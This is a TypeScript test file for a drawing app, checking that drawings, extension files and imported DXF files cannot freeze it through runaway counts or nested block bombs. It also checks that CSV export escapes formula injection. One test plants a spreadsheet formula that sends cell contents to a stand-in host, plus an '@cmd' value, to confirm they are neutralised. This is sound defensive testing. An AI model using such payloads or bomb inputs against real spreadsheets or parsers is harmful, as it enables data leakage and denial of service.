import { describe, expect, it } from 'vitest'
import { architecture } from '../../ext-architecture/src'
import { applyOps, createDocument, declarativeExtension, dxfOps, parseDocument, quantities, quantitiesCsv, Registry, serializeDocument, toSVG, type NodeInput } from '../src'

/** Values that come from a drawing or an extension file must never freeze the app. */
describe('limits on what one object draws', () => {
  const extension = (draw: unknown[], params: unknown[] = [{ key: 'n', label: 'N', type: 'number', default: 3 }]) =>
    new Registry().use(declarativeExtension({ format: 'opencalque-extension', formatVersion: 1, id: 'test', name: 'Test', version: '1', objects: [{ kind: 'test.thing', label: 'Thing', params, draw }] }))

  it('stops a repeat whose condition is never true', () => {
    const registry = extension([{ repeat: { count: 'n' }, when: 'i < 0', path: [[0, 0], ['i', 10]] }])
    const kind = registry.parametric.get('test.thing')!
    const start = performance.now()
    expect(kind.build({ n: 1e12 }, {})).toEqual([])
    expect(performance.now() - start).toBeLessThan(1000)
  })

  it('draws nothing for a count that is not a number', () => {
    const registry = extension([{ repeat: { count: '1 / 0' }, path: [[0, 0], ['i', 10]] }])
    expect(registry.parametric.get('test.thing')!.build({ n: 3 }, {})).toEqual([])
  })

  it('gives a stair no more than five hundred steps, whatever it is told', () => {
    const stair = new Registry().use(architecture).parametric.get('arch.stair')!
    const start = performance.now()
    const drawn = stair.build({ width: 900, steps: 1e9, tread: 270 }, {})
    expect(drawn.length).toBeLessThan(520)
    expect(stair.build({ width: 900, steps: Number.NaN, tread: 270 }, {}).length).toBeGreaterThan(0)
    expect(performance.now() - start).toBeLessThan(1000)
  })
})

/** A DXF from the lines of its blocks and of its entities. */
const dxf = (blocks: (string | number)[], entities: (string | number)[]) =>
  ['0', 'SECTION', '2', 'BLOCKS', ...blocks, '0', 'ENDSEC', '0', 'SECTION', '2', 'ENTITIES', ...entities, '0', 'ENDSEC', '0', 'EOF'].join('\n')

describe('limits on what an imported or shared file can ask for', () => {
  const within = (ms: number, run: () => void) => {
    const start = performance.now()
    run()
    expect(performance.now() - start).toBeLessThan(ms)
  }

  it('stops blocks that only place blocks, many times over', () => {
    const blocks = Array.from({ length: 9 }, (_, n) => ['0', 'BLOCK', '2', `B${n}`, '10', 0, '20', 0, ...(n < 8 ? Array.from({ length: 50 }, () => ['0', 'INSERT', '2', `B${n + 1}`, '10', 0, '20', 0]).flat() : []), '0', 'ENDBLK']).flat()
    within(30_000, () => expect(dxfOps(createDocument(), 'page_1', dxf(blocks, ['0', 'INSERT', '2', 'B0', '10', 0, '20', 0])).added).toBe(0))
  }, 60_000)

  it('counts what it leaves out, a window frame placed many times over', () => {
    const held = Array.from({ length: 2000 }, () => ['0', 'LINE', '5', 'F', '10', 0, '20', 0, '11', 1, '21', 1]).flat()
    const blocks = [
      ['0', 'BLOCK', '2', 'B0', '10', 0, '20', 0, ...held, '0', 'ENDBLK'],
      ...[1, 2, 3, 4, 5].map((n) => ['0', 'BLOCK', '2', `B${n}`, '10', 0, '20', 0, ...Array.from({ length: 10 }, () => ['0', 'INSERT', '2', `B${n - 1}`, '10', 0, '20', 0]).flat(), '0', 'ENDBLK']),
    ].flat()
    const entities = ['0', 'VIEWPORT', '340', 'F', '0', 'INSERT', '2', 'B5', '10', 0, '20', 0]
    within(5000, () => dxfOps(createDocument(), 'page_1', dxf(blocks, entities)))
  }, 60_000)

  it('makes no more of a hatch than the file holds, whatever its counts say', () => {
    const huge = 2_000_000_000
    for (const outline of [
      ['92', 2, '72', 0, '73', 1, '93', huge],
      ['92', 0, '93', huge],
      ['92', 0, '93', 1, '72', 4, '94', 3, '95', huge, '96', huge, '97', huge],
      ['92', 0, '93', 1, '72', 2, '10', 0, '20', 0, '40', 5, '50', 0, '51', 1e12, '73', 1],
    ]) {
      within(2000, () => dxfOps(createDocument(), 'page_1', dxf([], ['0', 'HATCH', '2', 'SOLID', '70', 1, '91', huge, ...outline, '97', huge])))
    }
  })

  it('draws a wall a million kilometres long without listing every square it crosses', () => {
    const doc = applyOps(createDocument(), [{ op: 'add_node', node: { type: 'wall', id: 'w', parent: 'page_1', a: { x: 0, y: 0 }, b: { x: 1e13, y: 1e13 }, thickness: 200 } as NodeInput }])
    within(2000, () => expect(toSVG(parseDocument(JSON.parse(serializeDocument(doc))), 'page_1', new Registry())).toContain('<path'))
  })

  it('gives a sofa a bounded number of cushions', () => {
    const architectureOnly = new Registry().use(architecture)
    for (const [kind, props] of [['arch.sofa.corner', { length: 1e12, returnLength: 1e12 }], ['arch.sofa.corner', { length: Infinity }]] as const) {
      const sofa = architectureOnly.parametric.get(kind)!
      within(2000, () => expect(sofa.build(architectureOnly.resolveProps(sofa, props), {}).length).toBeLessThan(2100))
    }
  })

  it('writes no cell of the quantities that a spreadsheet would run', () => {
    const doc = applyOps(createDocument(), [{ op: 'add_node', node: { type: 'wall', id: 'w', parent: 'page_1', a: { x: 0, y: 0 }, b: { x: 1000, y: 0 }, thickness: 200 } as NodeInput }])
    const csv = quantitiesCsv(quantities(doc, 'page_1', new Registry()), { labels: undefined })
    expect(csv).not.toContain("'")
    const hostile = quantities(doc, 'page_1', new Registry())
    hostile.walls[0] = { ...hostile.walls[0], name: '=HYPERLINK("http://x/?"&A1,"click")', material: ' @cmd' }
    const out = quantitiesCsv(hostile)
    expect(out).toContain(`"'=HYPERLINK(""http://x/?""&A1,""click"")",' @cmd,`)
  })
})
